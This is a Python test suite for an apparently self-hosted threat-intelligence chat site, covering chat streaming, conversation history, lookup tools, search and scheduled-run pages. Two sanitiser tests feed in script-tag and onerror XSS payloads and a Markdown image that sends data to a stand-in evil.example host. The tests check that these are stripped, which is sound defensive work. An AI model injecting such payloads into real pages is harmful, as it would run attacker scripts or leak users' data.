"""The web site, driven over HTTP against the real graph and a real database.

Only the model is scripted. The site's job is to carry a message into the graph
and an answer back out, so everything between those two points stays real.
"""

import asyncio
import json
from collections.abc import Awaitable, Callable
from dataclasses import replace
from datetime import UTC, datetime, timedelta
from pathlib import Path
from typing import Any
from unittest.mock import AsyncMock, Mock
from uuid import uuid4

import httpx
from langchain_core.messages import AIMessage
from langchain_core.tools import BaseTool, tool
from langgraph.checkpoint.sqlite.aio import AsyncSqliteSaver
from phoenix_fixture import write_trace
from test_scheduled_run_history import write_record

from oris.chat import RoutingDecision, create_oris_graph
from oris.config import Settings, load_settings, save_settings
from oris.knowledge import KnowledgeRepository
from oris.launch_agent import SERVICES, LaunchAgentPaths
from oris.prompts import system_prompt
from oris.scheduled_run_history import ScheduledRunHistory
from oris.scheduled_runs import ScheduledRunRecordBase
from oris.schedules import ScheduleConfig
from oris.threat_reports import ThreatReportStore
from oris.web import create_app
from oris.web_login import WebLogin

PASSWORD = "correct horse"
SITE_SETTINGS = Settings(
    local_llm_base_url="http://llm.test/v1",
    local_llm_model="model-a",
    local_llm_api_key="original-key",
)


def _model(answer: str | Exception) -> Mock:
    model = Mock()
    if isinstance(answer, Exception):
        model.invoke.side_effect = answer
    else:
        model.invoke.return_value = AIMessage(content=answer)
    return model


async def _threatsyft_not_used() -> dict[str, BaseTool]:
    raise AssertionError("this test should not reach ThreatSyft")


async def _search_not_used() -> BaseTool:
    raise AssertionError("this test should not reach Net-Razor")


async def _shows_not_used() -> BaseTool:
    raise AssertionError("this test should not list the podcast shows")


async def _ask(
    client: httpx.AsyncClient, conversation: object, text: str, mode: str = "chat"
) -> list[dict[str, Any]]:
    """Send one message and return every line of the streamed reply."""
    response = await client.post(
        f"/api/chat/{conversation}", json={"text": text, "mode": mode}
    )
    assert response.status_code == 200, response.text
    return [json.loads(line) for line in response.text.splitlines()]


def _visit(
    tmp_path: Path,
    model: Mock,
    visit: Callable[[httpx.AsyncClient], Awaitable[Any]],
    load_threatsyft: Callable[
        [], Awaitable[dict[str, BaseTool]]
    ] = _threatsyft_not_used,
    load_search: Callable[[], Awaitable[BaseTool]] = _search_not_used,
    load_podcast_shows: Callable[[], Awaitable[BaseTool]] = _shows_not_used,
    web_research_graph: Mock | None = None,
    log_in: bool = True,
    **site: Any,
) -> Any:
    site.setdefault("knowledge", KnowledgeRepository(tmp_path / "knowledge.sqlite"))
    site.setdefault("evidence", ThreatReportStore(tmp_path / "evidence", 30))
    site.setdefault("trace_database_path", tmp_path / "phoenix.db")
    if "settings_file" not in site:
        site["settings_file"] = tmp_path / "settings.json"
        if not site["settings_file"].exists():
            save_settings(SITE_SETTINGS, site["settings_file"])
    site.setdefault("running_settings", SITE_SETTINGS)
    if "login" not in site:
        site["login"] = WebLogin(tmp_path / "web-login.json")
        if not site["login"].has_password():
            site["login"].set_password(PASSWORD)
    # Never installed, so no test asks this machine's launchd about anything.
    site.setdefault(
        "services",
        {
            name: replace(
                LaunchAgentPaths.from_project_root(tmp_path, name),
                installed=tmp_path / f"{name}.plist",
            )
            for name in SERVICES
        },
    )

    async def run() -> Any:
        database_path = tmp_path / "checkpoints.sqlite"
        async with AsyncSqliteSaver.from_conn_string(str(database_path)) as saver:
            graph = create_oris_graph(
                web_research_graph or Mock(), Mock(), Mock(), model, checkpointer=saver
            )
            transport = httpx.ASGITransport(
                app=create_app(
                    graph,
                    database_path,
                    load_threatsyft,
                    load_search,
                    load_podcast_shows,
                    **site,
                )
            )
            async with httpx.AsyncClient(
                transport=transport, base_url="https://oris"
            ) as client:
                if log_in:
                    answer = await client.post(
                        "/api/login", json={"password": PASSWORD}
                    )
                    assert answer.status_code == 200, answer.text
                return await visit(client)

    return asyncio.run(run())


def test_a_message_is_answered_by_plain_chat_with_formatting(tmp_path: Path) -> None:
    """The model answers directly, with no routing, and Markdown becomes HTML."""
    model = _model("This is **bold**.")

    async def visit(client: httpx.AsyncClient) -> list[dict[str, Any]]:
        return await _ask(client, uuid4(), "Hello")

    *steps, outcome = _visit(tmp_path, model, visit)

    assert steps[0] == {"step": "Thinking"}
    assert {"step": "direct chat"} in steps
    assert "<strong>bold</strong>" in outcome["html"]
    assert outcome["route"] == "chat"
    assert outcome["chosen"] is False
    assert model.invoke.call_args_list[0].args[0][-1].content == "Hello"
    model.with_structured_output.return_value.invoke.assert_not_called()


def test_a_conversation_comes_back_and_stays_separate(tmp_path: Path) -> None:
    """Reloading shows this conversation's turns and no other conversation's."""
    conversation, other = uuid4(), uuid4()
    model = _model("An *answer*.")

    async def visit(client: httpx.AsyncClient) -> tuple[Any, Any]:
        await _ask(client, conversation, "<b>Hi</b>")
        kept = await client.get(f"/api/chat/{conversation}")
        empty = await client.get(f"/api/chat/{other}")
        return kept.json(), empty.json()

    kept, empty = _visit(tmp_path, model, visit)

    assert kept["messages"][0] == {"role": "you", "text": "<b>Hi</b>"}
    assert kept["messages"][1]["role"] == "oris"
    assert "<em>answer</em>" in kept["messages"][1]["html"]
    assert empty["messages"] == []


def test_an_answer_cannot_put_html_or_images_on_the_page(tmp_path: Path) -> None:
    """Answers can carry text from the open web, so none of it may run or load."""
    model = _model(
        "<script>alert(1)</script>\n\n"
        "<img src=x onerror=alert(1)>\n\n"
        "![leak](https://evil.example/?data=secret)\n"
    )

    async def visit(client: httpx.AsyncClient) -> list[dict[str, Any]]:
        return await _ask(client, uuid4(), "Hello")

    rendered = _visit(tmp_path, model, visit)[-1]["html"]

    assert "<script" not in rendered
    assert "<img" not in rendered


def test_a_table_in_an_answer_is_drawn_as_a_table(tmp_path: Path) -> None:
    """Models answer in tables often, and plain Markdown leaves them as pipes."""
    model = _model("| a | b |\n|---|---|\n| 1 | 2 |\n")

    async def visit(client: httpx.AsyncClient) -> list[dict[str, Any]]:
        return await _ask(client, uuid4(), "Hello")

    assert "<table>" in _visit(tmp_path, model, visit)[-1]["html"]


def test_a_failed_turn_says_why_and_leaves_no_trace(tmp_path: Path) -> None:
    """The reader sees the reason, and the failed request is not in the history."""
    conversation = uuid4()
    model = _model(RuntimeError("model offline"))

    async def visit(client: httpx.AsyncClient) -> tuple[Any, Any]:
        failed = await _ask(client, conversation, "Hi")
        history = await client.get(f"/api/chat/{conversation}")
        return failed[-1], history.json()

    knowledge = KnowledgeRepository(tmp_path / "knowledge.sqlite")
    failed, history = _visit(tmp_path, model, visit, knowledge=knowledge)

    assert "model offline" in failed["error"]
    assert history["messages"] == []
    assert knowledge.count_by_source_ref(str(conversation)) == 0


def test_auto_says_which_route_the_router_chose_and_archives_the_answer(
    tmp_path: Path,
) -> None:
    """In Auto the router decides, and the reader is told what it decided."""
    conversation = uuid4()
    model = _model("Routed answer.")
    model.with_structured_output.return_value.invoke.return_value = RoutingDecision(
        route="chat", resolved_request="Hello"
    )
    knowledge = KnowledgeRepository(tmp_path / "knowledge.sqlite")

    async def visit(client: httpx.AsyncClient) -> list[dict[str, Any]]:
        return await _ask(client, conversation, "Hello", mode="auto")

    outcome = _visit(tmp_path, model, visit, knowledge=knowledge)[-1]

    assert outcome["route"] == "chat"
    assert outcome["chosen"] is True
    assert knowledge.count_by_source_ref(str(conversation)) == 1


def test_stopping_a_turn_ends_it_and_archives_nothing(tmp_path: Path) -> None:
    """Stop cancels the running turn; nothing it would have saved is saved."""
    conversation = uuid4()
    research = Mock()
    research.ainvoke = AsyncMock(side_effect=lambda _: asyncio.Event().wait())
    knowledge = KnowledgeRepository(tmp_path / "knowledge.sqlite")

    async def visit(client: httpx.AsyncClient) -> tuple[Any, int, int]:
        # The test client hands back a reply only once it is complete, so the
        # request runs alongside while Stop is pressed.
        asked = asyncio.create_task(_ask(client, conversation, "Q", "web_research"))
        while (
            stopped := await client.post(f"/api/chat/{conversation}/stop")
        ).status_code == 404:
            await asyncio.sleep(0.01)
        outcome = (await asked)[-1]
        nothing_left = await client.post(f"/api/chat/{conversation}/stop")
        return outcome, stopped.status_code, nothing_left.status_code

    outcome, stopped, nothing_left = _visit(
        tmp_path,
        _model("unused"),
        visit,
        web_research_graph=research,
        knowledge=knowledge,
    )

    assert stopped == 204
    assert "stopped" in outcome
    assert nothing_left == 404
    assert knowledge.count_by_source_ref(str(conversation)) == 0


def test_a_conversation_is_listed_by_the_name_given_after_its_first_answer(
    tmp_path: Path,
) -> None:
    """Named once, newest first; a later turn neither renames nor asks again."""
    earlier, later = str(uuid4()), str(uuid4())
    model = Mock()
    model.invoke.side_effect = [
        AIMessage(content="An answer."),
        AIMessage(content="Earlier topic"),
        AIMessage(content="An answer."),
        AIMessage(content="Later topic"),
        AIMessage(content="An answer."),
    ]

    async def visit(client: httpx.AsyncClient) -> Any:
        await _ask(client, earlier, "First question")
        await _ask(client, later, "Other question")
        await _ask(client, earlier, "Latest question")
        return (await client.get("/api/conversations")).json()["conversations"]

    listed = _visit(tmp_path, model, visit)

    assert [(c["id"], c["title"]) for c in listed] == [
        (earlier, "Earlier topic"),
        (later, "Later topic"),
    ]
    assert model.invoke.call_count == 5


def test_a_conversation_that_cannot_be_named_keeps_its_answer(
    tmp_path: Path,
) -> None:
    """Naming is extra: its failure costs the name, never the answer."""
    conversation = str(uuid4())
    model = Mock()
    model.invoke.side_effect = [AIMessage(content="An answer."), RuntimeError("busy")]

    async def visit(client: httpx.AsyncClient) -> Any:
        outcome = (await _ask(client, conversation, "What is LangGraph?"))[-1]
        listed = (await client.get("/api/conversations")).json()["conversations"]
        return outcome, listed

    outcome, listed = _visit(tmp_path, model, visit)

    assert "An answer." in outcome["html"]
    assert listed[0]["title"] == "What is LangGraph?"


def test_deleting_a_conversation_takes_its_answers_and_evidence_and_nothing_else(
    tmp_path: Path,
) -> None:
    """A deleted conversation leaves nothing behind for `/recall` or on disk."""
    doomed, kept = str(uuid4()), str(uuid4())
    knowledge = KnowledgeRepository(tmp_path / "knowledge.sqlite")
    evidence = ThreatReportStore(tmp_path / "evidence", 30)
    for thread in (doomed, kept):
        knowledge.add_exchange(
            thread_id=thread, request="Q", answer="A", selected_mode="chat"
        )
        evidence.save("8.8.8.8", {"provider": "result"}, thread_id=thread)

    async def visit(client: httpx.AsyncClient) -> tuple[int, Any, Any]:
        for thread in (doomed, kept):
            await _ask(client, thread, "Hello")
        deleted = await client.delete(f"/api/chat/{doomed}")
        listed = (await client.get("/api/conversations")).json()["conversations"]
        history = (await client.get(f"/api/chat/{doomed}")).json()["messages"]
        return deleted.status_code, [c["id"] for c in listed], history

    status, listed, history = _visit(
        tmp_path, _model("An answer."), visit, knowledge=knowledge, evidence=evidence
    )

    assert status == 204
    assert listed == [kept]
    assert history == []
    assert knowledge.count_by_source_ref(doomed) == 0
    assert knowledge.count_by_source_ref(kept) == 2
    assert [report.thread_id for report in evidence.recent()] == [kept]


def test_the_address_of_the_site_opens_a_new_conversation(tmp_path: Path) -> None:
    """Each visit gets its own conversation, whose page can then be loaded."""

    async def visit(client: httpx.AsyncClient) -> tuple[str, str, httpx.Response]:
        first = (await client.get("/")).headers["location"]
        second = (await client.get("/")).headers["location"]
        return first, second, await client.get(first)

    first, second, page = _visit(tmp_path, _model("unused"), visit)

    assert first.startswith("/chat/")
    assert first != second
    assert page.status_code == 200
    assert "text/html" in page.headers["content-type"]


ENRICHED = {
    "ok": True,
    "tool": "enrich",
    "query": {"indicator": "8.8.8.8"},
    "data": {
        "indicator": "8.8.8.8",
        "indicator_type": "ip",
        "source_summary": {"ok": 1, "failed": 1},
        "sources": {
            "dns": {"ok": True, "data": {"names": ["dns.google"]}},
            "shodan": {
                "ok": False,
                "code": "authentication_error",
                "message": "Shodan rejected the configured API key.",
                "details": {"status_code": 401},
            },
        },
        "warnings": [],
    },
    "error": None,
}

LOOKED_UP = {
    "ok": True,
    "tool": "lookup",
    "query": {"reference": "APT29"},
    "data": {
        "reference": "APT29",
        "reference_type": "name",
        "source_summary": {"ok": 1, "failed": 1},
        "sources": {
            "misp_actor": {"ok": True, "data": {"name": "APT29"}},
            "ransomware": {
                "ok": False,
                "code": "not_found",
                "message": "APT29 does not appear in the local leak-site claims.",
            },
        },
        "warnings": [],
    },
    "error": None,
}


ENRICHMENT_STATUS = {
    "ok": True,
    "tool": "enrichment_status",
    "query": {},
    "data": {
        "providers": {
            "shodan": {
                "api_keys": {"SHODAN_API_KEY": False},
                "configured": False,
                "key_optional": False,
                "usable": False,
                "indicator_types": ["ip"],
            }
        },
        "keyless_sources": {"dns": "DNS records."},
        "secret_values_returned": False,
    },
    "error": None,
}

KNOWLEDGE_STATUS = {
    "ok": True,
    "tool": "knowledge_status",
    "query": {},
    "data": {
        "ready": True,
        "snapshots": {
            "kev": {
                "status": "available",
                "file_modified_at": "2026-08-12T01:32:17+00:00",
                "setup_command": "threatsyft-update kev",
                "counts": {"vulnerabilities": 1665},
            }
        },
    },
    "error": None,
}


def _threatsyft(calls: list[str]) -> Callable[[], Awaitable[dict[str, BaseTool]]]:
    """Real LangChain tools answering the way the MCP adapter's tools do."""

    @tool("enrich", response_format="content_and_artifact")
    async def enrich(indicator: str) -> tuple[str, dict[str, Any]]:
        """Stand in for ThreatSyft's enrich tool."""
        calls.append(indicator)
        return "", {"structured_content": ENRICHED}

    @tool("lookup", response_format="content_and_artifact")
    async def lookup(reference: str) -> tuple[str, dict[str, Any]]:
        """Stand in for ThreatSyft's lookup tool."""
        calls.append(reference)
        return "", {"structured_content": LOOKED_UP}

    @tool("enrichment_status", response_format="content_and_artifact")
    async def enrichment_status() -> tuple[str, dict[str, Any]]:
        """Stand in for ThreatSyft's enrichment_status tool."""
        return "", {"structured_content": ENRICHMENT_STATUS}

    @tool("knowledge_status", response_format="content_and_artifact")
    async def knowledge_status() -> tuple[str, dict[str, Any]]:
        """Stand in for ThreatSyft's knowledge_status tool."""
        return "", {"structured_content": KNOWLEDGE_STATUS}

    async def load() -> dict[str, BaseTool]:
        return {
            "enrich": enrich,
            "lookup": lookup,
            "enrichment_status": enrichment_status,
            "knowledge_status": knowledge_status,
        }

    return load


def test_a_lookup_shows_exactly_what_threatsyft_returned(tmp_path: Path) -> None:
    """Every source arrives unaltered and in order, including the failed ones."""
    calls: list[str] = []

    async def visit(client: httpx.AsyncClient) -> httpx.Response:
        return await client.post("/api/tools/enrich", json={"indicator": "8.8.8.8"})

    response = _visit(tmp_path, _model("unused"), visit, _threatsyft(calls))

    assert response.status_code == 200
    assert response.json() == ENRICHED
    assert list(response.json()["data"]["sources"]) == ["dns", "shodan"]
    assert calls == ["8.8.8.8"]


def test_a_cve_or_threat_actor_goes_to_threatsyfts_lookup_tool(tmp_path: Path) -> None:
    """References use lookup, and its result arrives unaltered."""
    calls: list[str] = []

    async def visit(client: httpx.AsyncClient) -> httpx.Response:
        return await client.post("/api/tools/lookup", json={"reference": "APT29"})

    response = _visit(tmp_path, _model("unused"), visit, _threatsyft(calls))

    assert response.status_code == 200
    assert response.json() == LOOKED_UP
    assert calls == ["APT29"]


def test_the_page_can_only_reach_the_tools_it_offers(tmp_path: Path) -> None:
    """Any other ThreatSyft tool is refused before anything is connected."""
    loads: list[int] = []

    async def counted_load() -> dict[str, BaseTool]:
        loads.append(1)
        return {}

    async def visit(client: httpx.AsyncClient) -> httpx.Response:
        return await client.post("/api/tools/extract_iocs", json={"text": "1.1.1.1"})

    response = _visit(tmp_path, _model("unused"), visit, counted_load)

    assert response.status_code == 404
    assert loads == []


def test_threatsyft_connects_on_the_first_lookup_and_only_once(
    tmp_path: Path,
) -> None:
    """The site starts without ThreatSyft, and lookups reuse one connection."""
    loads: list[int] = []
    load_tool = _threatsyft([])

    async def counted_load() -> dict[str, BaseTool]:
        loads.append(1)
        return await load_tool()

    async def visit(client: httpx.AsyncClient) -> tuple[int, int]:
        await client.get("/tools")
        before = len(loads)
        for _ in range(2):
            await client.post("/api/tools/enrich", json={"indicator": "8.8.8.8"})
        return before, len(loads)

    assert _visit(tmp_path, _model("unused"), visit, counted_load) == (0, 1)


def test_threatsyft_being_unavailable_says_why_and_chat_still_works(
    tmp_path: Path,
) -> None:
    """A missing lookup service costs the lookup, not the rest of the site."""

    async def unavailable() -> dict[str, BaseTool]:
        raise ValueError("THREATSYFT_ROOT is required")

    async def visit(client: httpx.AsyncClient) -> tuple[httpx.Response, Any]:
        failed = await client.post("/api/tools/enrich", json={"indicator": "8.8.8.8"})
        chat = await _ask(client, uuid4(), "Hello")
        return failed, chat[-1]

    failed, chat = _visit(tmp_path, _model("Hi."), visit, unavailable)

    assert failed.status_code == 502
    assert "THREATSYFT_ROOT is required" in failed.json()["error"]
    assert "Hi." in chat["html"]


def test_the_status_page_reports_providers_and_catalogs(tmp_path: Path) -> None:
    """Both of ThreatSyft's status answers arrive unaltered, side by side."""

    async def visit(client: httpx.AsyncClient) -> httpx.Response:
        return await client.get("/api/status")

    response = _visit(tmp_path, _model("unused"), visit, _threatsyft([]))

    assert response.status_code == 200
    assert response.json() == {
        "enrichment": ENRICHMENT_STATUS,
        "knowledge": KNOWLEDGE_STATUS,
    }


def test_the_status_page_says_why_when_threatsyft_is_unavailable(
    tmp_path: Path,
) -> None:
    """The one page about whether ThreatSyft works must survive it not working."""

    async def unavailable() -> dict[str, BaseTool]:
        raise ValueError("THREATSYFT_ROOT is required")

    async def visit(client: httpx.AsyncClient) -> httpx.Response:
        return await client.get("/api/status")

    response = _visit(tmp_path, _model("unused"), visit, unavailable)

    assert response.status_code == 502
    assert "THREATSYFT_ROOT is required" in response.json()["error"]


def test_the_status_tools_cannot_be_called_as_lookups(tmp_path: Path) -> None:
    """Being loaded for the status page does not put them in the lookup route."""

    async def visit(client: httpx.AsyncClient) -> httpx.Response:
        return await client.post("/api/tools/knowledge_status", json={})

    response = _visit(tmp_path, _model("unused"), visit, _threatsyft([]))

    assert response.status_code == 404


def test_the_pages_and_shared_files_are_served(tmp_path: Path) -> None:
    """Every page's files exist where the site says, and are never kept stale."""
    wanted = {
        "/tools": "text/html",
        "/troubleshooting": "text/html",
        "/runs": "text/html",
        "/runs/any-run": "text/html",
        "/search": "text/html",
        "/web.css": "text/css",
        "/web.js": "javascript",
    }

    async def visit(client: httpx.AsyncClient) -> dict[str, httpx.Response]:
        return {path: await client.get(path) for path in wanted}

    responses = _visit(tmp_path, _model("unused"), visit)

    for path, content_type in wanted.items():
        assert responses[path].status_code == 200, path
        assert content_type in responses[path].headers["content-type"], path
        # An update must reach a browser that has the old copy cached.
        assert responses[path].headers["cache-control"] == "no-cache", path


SCHEDULE = ScheduleConfig.model_validate(
    {
        "timezone": "America/Detroit",
        "jobs": [
            {
                "id": job_id,
                "enabled": enabled,
                "cron": "0 7 * * *",
                "task": "web_research",
                "prompt": "Research.",
                "date_window": "previous_day",
                "search_category": "news",
            }
            for job_id, enabled in [("good-job", True), ("paused-job", False)]
        ],
    }
)


def _runs_site(tmp_path: Path) -> dict[str, Any]:
    return {
        "runs": ScheduledRunHistory(tmp_path / "scheduled"),
        "running_settings": SITE_SETTINGS.model_copy(update={"schedule": SCHEDULE}),
    }


def _get(tmp_path: Path, path: str, site: dict[str, Any]) -> httpx.Response:
    async def visit(client: httpx.AsyncClient) -> httpx.Response:
        return await client.get(path)

    return _visit(tmp_path, _model("unused"), visit, **site)


def test_each_job_says_when_it_next_runs(tmp_path: Path) -> None:
    """A disabled job has no next run."""
    jobs = _get(tmp_path, "/api/runs", _runs_site(tmp_path)).json()["jobs"]
    by_id = {job["id"]: job for job in jobs}

    next_run = datetime.fromisoformat(by_id["good-job"]["next_run"])
    assert next_run > datetime.now(UTC)
    assert by_id["paused-job"]["enabled"] is False
    assert by_id["paused-job"]["next_run"] is None


def test_recent_runs_are_newest_first_and_failures_say_why(tmp_path: Path) -> None:
    """A failed run keeps no report, so its row is the only trace of it."""
    site = _runs_site(tmp_path)
    root = tmp_path / "scheduled"
    write_record(root, "news", "2026-08-30T07:00:00Z", "older")
    write_record(
        root,
        "news",
        "2026-08-31T07:00:00Z",
        "newer",
        status="failed",
        error="model offline",
        with_report=False,
    )

    runs = _get(tmp_path, "/api/runs", site).json()["runs"]

    assert [run["run_id"] for run in runs] == ["newer", "older"]
    assert runs[0]["status"] == "failed"
    assert runs[0]["error"] == "model offline"
    assert runs[0]["has_report"] is False
    assert runs[1]["has_report"] is True


def test_a_shortened_list_says_how_much_it_left_out(tmp_path: Path) -> None:
    """A list that quietly stops at a limit reads as the complete history."""
    site = _runs_site(tmp_path)
    for day in range(1, 23):
        write_record(
            tmp_path / "scheduled",
            "news",
            f"2026-08-{day:02d}T07:00:00Z",
            f"run-{day}",
        )

    body = _get(tmp_path, "/api/runs", site).json()

    assert len(body["runs"]) == 20
    assert body["total"] == 22


def test_a_report_opens_formatted_and_safe(tmp_path: Path) -> None:
    """Reports are built from web pages, so they get the same care as answers."""
    site = _runs_site(tmp_path)
    root = tmp_path / "scheduled"
    write_record(root, "news", "2026-08-30T07:00:00Z", "with-report")
    next(root.glob("news/*.md")).write_text(
        "# Heading\n\n<script>alert(1)</script>\n\n![x](https://evil.example/a)\n",
        encoding="utf-8",
    )

    body = _get(tmp_path, "/api/runs/with-report", site).json()

    assert "<h1>Heading</h1>" in body["html"]
    assert "<script" not in body["html"]
    assert "<img" not in body["html"]
    assert body["run"]["job_id"] == "news"


def test_a_run_with_no_report_opens_with_its_reason(tmp_path: Path) -> None:
    """Failures are worth opening, and there is simply no report to show."""
    site = _runs_site(tmp_path)
    write_record(
        tmp_path / "scheduled",
        "news",
        "2026-08-30T07:00:00Z",
        "failed-run",
        status="failed",
        error="model offline",
        with_report=False,
    )

    body = _get(tmp_path, "/api/runs/failed-run", site).json()

    assert body["html"] is None
    assert body["run"]["error"] == "model offline"


def test_a_run_must_be_named_exactly(tmp_path: Path) -> None:
    """A partial ID could open the wrong run, so it opens nothing."""
    site = _runs_site(tmp_path)
    write_record(tmp_path / "scheduled", "news", "2026-08-30T07:00:00Z", "abcdef-123")

    assert _get(tmp_path, "/api/runs/abcdef", site).status_code == 404


def _many_runs(tmp_path: Path, count: int, job: str = "news", start: int = 0) -> None:
    """Record `count` runs an hour apart, so `run-0` is always the oldest."""
    first = datetime(2026, 8, 1, tzinfo=UTC)
    for number in range(start, start + count):
        started = first + timedelta(hours=number)
        write_record(
            tmp_path / "scheduled",
            job,
            started.strftime("%Y-%m-%dT%H:%M:%SZ"),
            f"run-{number}",
        )


def test_run_now_runs_the_job_once_and_says_how_it_ended(tmp_path: Path) -> None:
    """A second press while the job is still running does not start another."""
    started: list[str] = []
    release = asyncio.Event()

    async def run_job(job_id: str) -> ScheduledRunRecordBase:
        started.append(job_id)
        await release.wait()
        return ScheduledRunRecordBase(
            job_id=job_id,
            run_id=uuid4(),
            started_at=datetime.now(UTC),
            status="failed",
            error="provider offline",
        )

    async def visit(client: httpx.AsyncClient) -> tuple[Any, int]:
        first = asyncio.create_task(client.post("/api/jobs/daily-brief/run"))
        while not started:
            await asyncio.sleep(0.01)
        again = await client.post("/api/jobs/daily-brief/run")
        release.set()
        return (await first).json(), again.status_code

    outcome, again = _visit(tmp_path, _model("unused"), visit, run_job=run_job)

    assert started == ["daily-brief"]
    assert again == 409
    assert outcome["status"] == "failed"
    assert outcome["error"] == "provider offline"


def test_older_runs_can_be_reached_a_page_at_a_time(tmp_path: Path) -> None:
    """Each page continues from the last, and the final page is whatever is left."""
    site = _runs_site(tmp_path)
    _many_runs(tmp_path, 45)

    second = _get(tmp_path, "/api/runs?size=20&page=2", site).json()
    last = _get(tmp_path, "/api/runs?size=20&page=3", site).json()

    assert [run["run_id"] for run in second["runs"]][:2] == ["run-24", "run-23"]
    assert len(second["runs"]) == 20
    assert [run["run_id"] for run in last["runs"]] == [
        "run-4",
        "run-3",
        "run-2",
        "run-1",
        "run-0",
    ]
    assert second["total"] == 45
    assert second["page"] == 2


def test_a_page_can_hold_20_50_or_100_runs(tmp_path: Path) -> None:
    """Those three sizes work, and anything else falls back to the smallest."""
    site = _runs_site(tmp_path)
    _many_runs(tmp_path, 60)

    sizes = {
        wanted: len(_get(tmp_path, f"/api/runs?size={wanted}", site).json()["runs"])
        for wanted in ("20", "50", "100", "7", "lots")
    }

    assert sizes == {"20": 20, "50": 50, "100": 60, "7": 20, "lots": 20}
    assert _get(tmp_path, "/api/runs", site).json()["page_sizes"] == [20, 50, 100]


def test_a_nonsense_page_number_shows_the_first_page(tmp_path: Path) -> None:
    """The address can be edited by hand, and that must not break the page."""
    site = _runs_site(tmp_path)
    _many_runs(tmp_path, 3)

    for page in ("0", "-1", "soon"):
        body = _get(tmp_path, f"/api/runs?page={page}", site).json()
        assert [run["run_id"] for run in body["runs"]][0] == "run-2", page
        assert body["page"] == 1, page


def test_runs_can_be_narrowed_to_one_job(tmp_path: Path) -> None:
    """The count describes the filtered list, and every job stays selectable."""
    site = _runs_site(tmp_path)
    _many_runs(tmp_path, 3, job="news")
    _many_runs(tmp_path, 2, job="podcasts", start=3)

    body = _get(tmp_path, "/api/runs?job=podcasts", site).json()

    assert [run["job_id"] for run in body["runs"]] == ["podcasts", "podcasts"]
    assert body["total"] == 2
    assert body["job"] == "podcasts"
    assert body["job_ids"] == ["news", "podcasts"]


def test_paging_applies_within_the_chosen_job(tmp_path: Path) -> None:
    """Page two of one job is that job's next runs, not the whole history's."""
    site = _runs_site(tmp_path)
    _many_runs(tmp_path, 25, job="news")
    _many_runs(tmp_path, 25, job="podcasts", start=25)

    body = _get(tmp_path, "/api/runs?job=news&size=20&page=2", site).json()

    assert body["total"] == 25
    assert [run["run_id"] for run in body["runs"]][0] == "run-4"
    assert {run["job_id"] for run in body["runs"]} == {"news"}


SEARCH_ANSWER = {
    "call_id": "call-1",
    "topic": "langgraph",
    "requested_days": 7,
    "sources": {
        "hn": {
            "queried": True,
            "items_found": 1,
            "call_id": "call-2",
            "window": {"since": "2026-11-01T00:00:00+00:00", "until": None},
            "errors": [],
        },
        "x": {
            "queried": True,
            "items_found": 0,
            "call_id": None,
            "window": {"since": "2026-11-01T00:00:00+00:00", "until": None},
            "errors": [{"type": "expired", "message": "Sign in again."}],
        },
    },
    "results": {
        "hn": [
            {
                "source": "hn",
                "canonical_url": "https://news.ycombinator.com/item?id=1",
                "title": "A story",
                "text": "Some text",
                "author": {"handle": "someone", "display_name": "Someone"},
                "published_at": "2026-11-07T12:00:00+00:00",
            }
        ],
        "x": [],
    },
    "caveats": ["X search returned one or more errors."],
}


def _search(calls: list[dict[str, Any]]) -> Callable[[], Awaitable[BaseTool]]:
    """A real LangChain tool answering the way the MCP adapter's tools do."""

    @tool("net_razor_research", response_format="content_and_artifact")
    async def research(
        topic: str, sources: list[str], days: int, max_results_per_source: int
    ) -> tuple[str, dict[str, Any]]:
        """Stand in for Net-Razor's research tool."""
        calls.append(
            {
                "topic": topic,
                "sources": sources,
                "days": days,
                "max_results_per_source": max_results_per_source,
            }
        )
        return "", {"structured_content": SEARCH_ANSWER}

    async def load() -> BaseTool:
        calls.append({"loaded": True})
        return research

    return load


def test_a_search_asks_for_the_chosen_sources_and_shows_the_whole_answer(
    tmp_path: Path,
) -> None:
    """The page's choices reach Net-Razor, and its whole answer comes back."""
    calls: list[dict[str, Any]] = []

    async def visit(client: httpx.AsyncClient) -> httpx.Response:
        return await client.post(
            "/api/search",
            json={
                "query": "langgraph",
                "sources": ["hn", "x"],
                "days": 30,
                "limit": 25,
            },
        )

    response = _visit(tmp_path, _model("unused"), visit, load_search=_search(calls))

    assert response.status_code == 200
    assert response.json() == SEARCH_ANSWER
    assert calls[-1] == {
        "topic": "langgraph",
        "sources": ["hn", "x"],
        "days": 30,
        "max_results_per_source": 25,
    }


def test_the_podcast_menu_offers_each_configured_show_by_name(
    tmp_path: Path,
) -> None:
    """The menu names the shows Net-Razor is configured with, in its order."""

    @tool("net_razor_podcast_feeds", response_format="content_and_artifact")
    async def feeds() -> tuple[str, dict[str, Any]]:
        """Stand in for Net-Razor's feed list."""
        listing = {
            "shows": [
                {"show_title": "Risky Business", "episode_count": 3},
                {"show_title": "Darknet Diaries", "episode_count": 1},
            ],
            "errors": [],
        }
        return "", {"structured_content": listing}

    async def load() -> BaseTool:
        return feeds

    async def visit(client: httpx.AsyncClient) -> Any:
        return (await client.get("/api/podcasts")).json()

    listed = _visit(tmp_path, _model("unused"), visit, load_podcast_shows=load)

    assert listed == {"shows": ["Risky Business", "Darknet Diaries"]}


def test_net_razor_connects_on_the_first_search_and_only_once(tmp_path: Path) -> None:
    """Connecting is slow, so a second search reuses the first connection."""
    calls: list[dict[str, Any]] = []

    async def visit(client: httpx.AsyncClient) -> None:
        for _ in range(2):
            await client.post(
                "/api/search",
                json={"query": "a", "sources": ["hn"], "days": 7, "limit": 10},
            )

    _visit(tmp_path, _model("unused"), visit, load_search=_search(calls))

    assert calls.count({"loaded": True}) == 1
    assert len(calls) == 3


def test_net_razor_being_unavailable_says_why_and_chat_still_works(
    tmp_path: Path,
) -> None:
    """A missing Net-Razor costs the search page and nothing else."""

    async def broken() -> BaseTool:
        raise FileNotFoundError("Net-Razor Python executable not found")

    async def visit(client: httpx.AsyncClient) -> tuple[httpx.Response, Any]:
        search = await client.post(
            "/api/search", json={"query": "a", "sources": ["hn"]}
        )
        chat = await _ask(client, uuid4(), "Hello")
        return search, chat[-1]

    search, chat = _visit(tmp_path, _model("Hi."), visit, load_search=broken)

    assert search.status_code == 502
    assert "Net-Razor Python executable not found" in search.json()["error"]
    assert "Hi." in chat["html"]


def test_activity_lists_runs_newest_first_and_narrows_to_one_conversation(
    tmp_path: Path,
) -> None:
    """Each run carries the evidence it stored, and only its own."""
    traces = tmp_path / "phoenix.db"
    evidence = ThreatReportStore(tmp_path / "evidence", 30)
    started = datetime.now(UTC) - timedelta(minutes=10)
    write_trace(
        traces,
        trace_id="older",
        request="Check 8.8.8.8",
        thread_id="a",
        started_at=started,
    )
